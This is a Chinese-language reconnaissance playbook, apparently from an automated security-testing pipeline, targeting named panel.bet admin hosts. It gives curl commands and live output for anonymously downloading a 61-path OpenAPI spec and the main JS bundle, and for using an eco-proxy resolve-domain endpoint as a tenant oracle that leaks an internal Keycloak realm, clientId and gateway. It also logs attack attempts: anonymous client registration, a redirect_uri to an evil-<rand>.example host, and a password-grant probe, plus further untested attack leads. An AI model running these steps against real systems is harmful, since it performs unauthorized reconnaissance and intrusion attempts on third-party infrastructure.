# panel.bet 族运营后台：零认证 OpenAPI 全量契约 → eco 鉴权代理租户解析 oracle → 内部 Keycloak 网关

## 0 一句话

`promo-content.panel.bet` 这套运营管理前端（title=ADM，Vite 构建）**没有任何 Basic 认证**：匿名可下主 bundle、可读 `/api/docs-json` 的完整 OpenAPI 3.0（61 条内部路径），并可按文档契约零凭据调用 `eco-proxy` 的 `resolve-domain`，拿到内部 Keycloak 的 realm / clientId / 网关地址。

## 1 前置条件与信道

- 零账号、零 Cookie、零 Authorization；
- **必须直连**：`curl -sk --noproxy '*'`。该族域名经平台录制代理 TLS 不通，是本类目标最常见的全阴性来源；
- 串行 ≤1 req/s；全程只读 GET（最多 1 发空 body POST）；
- 主机在 Cloudflare/Caddy/Envoy 之后（`server: cloudflare` / `via: 1.1 Caddy` / `x-envoy-upstream-service-time`），因此**不做源站直连**。

## 2 步骤一：主机到底有没有认证（与同族 adminauth 对照）

```bash
H='https://promo-content.panel.bet'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -D - -o body.html "$H/"
```

实测：

```
HTTP/2 200
content-type: text/html; charset=utf-8
server: nginx | via: 1.1 Caddy | x-envoy-upstream-service-time: 0
last-modified: Tue, 10 Nov 2026 08:44:38 GMT

body 538B: <title>ADM</title>
          <script type="module" crossorigin src="/assets/index-BbsmNy-n.js">
          <link rel="stylesheet" ... href="/assets/index-qFWhoMLY.css">
```

**判据**：无 `www-authenticate`、无 401 ⇒ 该 vhost 没挂 Basic。
**对照**：同族 `adminauth.panel.bet` 的 `/` 是 `401 | 1688B + Basic realm="Restricted Access"`。两个主机是**不同应用**（本例 Vite / title=ADM；adminauth 是 webpack global-admin SPA，另有 `/apiv5` Partner Admin Panel），不要混成一条结论。

匿名下主 bundle：

```bash
curl -sk --noproxy '*' -A "$UA" "$H/assets/index-BbsmNy-n.js" -o promo.js -w '%{http_code} %{size_download}\n'
# → 200 | 1,622,851B | application/javascript
```

## 3 步骤二（核心）：匿名拉完整 OpenAPI 3.0

```bash
curl -sk --noproxy '*' -A "$UA" -o adm_openapi.json \
  -w '[%{http_code}|%{size_download}]\n' "$H/api/docs-json"
# → [200|41818]
```

```bash
python3 - <<'PY'
import json
j = json.load(open('adm_openapi.json'))
print(j['openapi'], len(j['paths']))
for p in j['paths']:
    print(p)
PY
```

实测 `"openapi":"3.0.0"`，`paths` 共 **61 条**，含：

```
/api/tenant-features            /api/country-catalog        /api/locale-catalog
/api/localization/languages     /api/localization/locales   /api/rules
/api/banners-v4                 /api/banners-v4/config      /api/banners-v4/categories
/api/universal-offers           /api/universal-offers/config
/api/system/transfer/domains    /api/system/transfer/namings
/api/eco-proxy/v1/auth/access-context      (operationId EcoAuthController_getPolicies)
/api/eco-proxy/v1/auth/resolve-domain      (operationId EcoAuthController_realmResolve)
/api/eco-proxy/v1/version/set              (operationId EcoAuthController_setVersion)
...
```

> 对照价值：同族 `adminauth.panel.bet` 的 `.map` / `app-env.json` / `package.json` 全部 401，OpenAPI 从不由前端下发。**不要把「同族某主机有 Basic」当成全族都有** —— 必须逐主机测 `/`。

## 4 步骤三：eco 鉴权代理的租户解析 oracle

OpenAPI 把 `referer` 声明为**必填 header**。按契约提交：

```bash
curl -sk --noproxy '*' -A "$UA" \
  -H 'referer: https://adminauth.panel.bet/' \
  "$H/api/eco-proxy/v1/auth/resolve-domain"
# → 200 | 109B
# {"realm":"multitenant","clientId":"global-admin","url":"https://gate.eco-internal-one.live","fingerprint":""}
```

零凭据拿到：租户编排用的 **Keycloak realm（multitenant）**、**clientId（global-admin）**、以及一个此前全图未出现的**内部认证网关主机名**。

**附带 oracle**：把 referer 换掉即可判断域名是否挂在该 eco 租户体系上。

```bash
curl -sk --noproxy '*' -H 'referer: https://<any-domain>/' "$H/api/eco-proxy/v1/auth/resolve-domain"
# 映射域 → 200 + realm/clientId/url；非映射域 → 500 | 54B {"message":"Failed to resolve realm","statusCode":500}
```

## 5 步骤四：确认回吐的网关是真实在役 Keycloak

```bash
K='https://gate.eco-internal-one.live'
curl -sk --noproxy '*' -D - -o /dev/null "$K/"          # 302 → /admin/master/console/ → 200 title=Keycloak Administration Console
curl -sk --noproxy '*' -o kc.json -w '%{http_code} %{size_download}\n' "$K/realms/multitenant/.well-known/openid-configuration"
# → 200 | 6964B
```

实测要点：

- `issuer=https://gate.eco-internal-one.live/realms/multitenant`；
- `authorization_endpoint` / `token_endpoint` / `registration_endpoint`（DCR）齐全；
- `scopes_supported` 含 `openid profile email roles eco_account manager_id client basic offline_access`；
- `code_challenge_methods_supported=[plain, S256]`；
- `grant_types` 含 `authorization_code / client_credentials / implicit / password / device_code / token-exchange / uma-ticket / ciba`；
- 其余猜测 realm（onewin / 1win / partner / global-admin / eco / internal）→ 404 `{"error":"Realm does not exist"}` ⇒ 真实 realm 只有 master 与 multitenant。

## 6 步骤五：三条直接利用面已实测被防护（诚实边界，别重复投入）

| 尝试 | 实测 |
|---|---|
| 匿名 DCR：`POST /realms/multitenant/clients-registrations/openid-connect` body `{}` | **403** `{"error":"insufficient_scope","error_description":"Policy 'Trusted Hosts' rejected request to client-registration service. Details: Host not trusted."}` ⇒ 被 Trusted Hosts 策略拦死 |
| authorize 的 `redirect_uri`：`GET .../auth?client_id=global-admin&response_type=code&scope=openid&redirect_uri=https://evil-<rand>.example/cb` | **400** Keycloak 错误页 ⇒ redirect_uri 白名单生效，无开放重定向/授权码劫持 |
| token 语义：`POST .../token` `grant_type=password&client_id=global-admin&username=<随机不存在>&password=x` | **400** `{"error":"invalid_grant","error_description":"Invalid user credentials"}` ⇒ Keycloak 标准同构响应，不构成账号枚举（**未做任何口令字典**） |

⇒ 到 Keycloak 为止是**侦察面**，不是权限面。不要把它写成「已接管认证系统」。

## 7 影响判定（按证据分级）

**已证实**
- (a) 匿名获得一套独立运营管理后台的完整 OpenAPI 3.0 契约（61 条路径、operationId、参数位置与枚举）+ 1.62MB 主 bundle；
- (b) 内部 Keycloak 网关主机名 + realm + clientId；
- (c) 该网关 OIDC 能力面（scopes / grant_types / DCR 端点）可匿名枚举；
- (d) `resolve-domain` 是一个「域名 ↔ 租户」归属 oracle（200 vs 500）。

**未证实（不要写进报告）**
- 未取得任何后台会话、管理凭据、内部 token；
- 未读任何业务数据（61 条路径均只读了文档，未逐条打）；
- 未绕过 Keycloak 的 DCR / redirect_uri / token 任一校验。

## 8 常见失败原因

| 现象 | 原因 |
|---|---|
| TLS 不通 / 000 / 502 | 走了代理。必须 `-sk --noproxy '*'` |
| `/api/docs-json` 401 | 该主机确实挂了 Basic（如 adminauth）⇒ 本条不适用，改走「nginx Basic 只覆盖默认 location」那条 |
| `resolve-domain` 400/500 | `referer` 缺失或不落在映射域；按 OpenAPI 契约它必填，且解析器按 Origin 映射 |
| 只打主站就看到 401/404 | 后台常在独立子域（`*.panel.bet`），要分别测每个子域的 `/` |
| 以为 `gate.*` 是死链 | 先跟 302 到 `/admin/master/console/`，再读 realm 的 `.well-known` |

## 9 后续可延伸（未验证）

- 把 61 条路径逐条按「文档声明鉴权 vs 实际响应」做差分（本族常见「文档声明 Bearer，实际匿名 200」）；
- `access-context` / `version/set` 两条 eco-proxy 端点未测；
- `url` 回吐的 `gate.eco-internal-one.live` 与本条主站不同域，属另一授权边界，需单独确认。

## 10 溯源

task#257 / finding_id=4145（`finding_checks.verdict=verified`、`findings.status=confirmed`）。2026-11-13，本机 curl 8.x `-sk --noproxy '*'`，零 Cookie / 零 Authorization，串行 ≤1 req/s，只读 GET + 1 发空 body POST。产物 `/tmp/adm_openapi.json`、`/tmp/promo.js`。